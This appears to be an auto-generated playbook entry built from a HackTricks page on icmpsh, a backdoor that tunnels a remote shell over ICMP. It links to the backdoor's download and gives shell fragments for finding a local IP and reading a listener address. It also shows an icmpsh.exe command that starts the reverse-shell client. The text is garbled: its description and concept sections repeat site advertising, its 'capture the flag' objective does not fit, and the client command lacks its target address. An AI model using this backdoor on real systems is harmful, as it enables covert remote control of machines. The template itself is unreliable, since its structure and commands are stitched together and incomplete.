# Client side

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A291A8621D31D18C`
> Repository: shishirsub10/hacktricks
> Original path: backdoors/icmpsh.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/backdoors/icmpsh.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @hacktricks_live. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos. Download the backdoor from: https://github.com/inquisb/icmpsh

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @hacktricks_live. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos. Download the backdoor from: https://github.com/inquisb/icmpsh

## Objective

Reproduce the documented solution for Client side and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
IPINT=$(ifconfig | grep "eth" | cut -d " " -f 1 | head -1)
IP=$(ifconfig "$IPINT" |grep "inet addr:" |cut -d ":" -f 2 |awk '{ print $1 }')
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
echo Please insert the IP where you want to listen
read IP
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
icmpsh.exe -t  -d 500 -b 30 -s 128
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `backdoors/icmpsh.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/backdoors/icmpsh.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
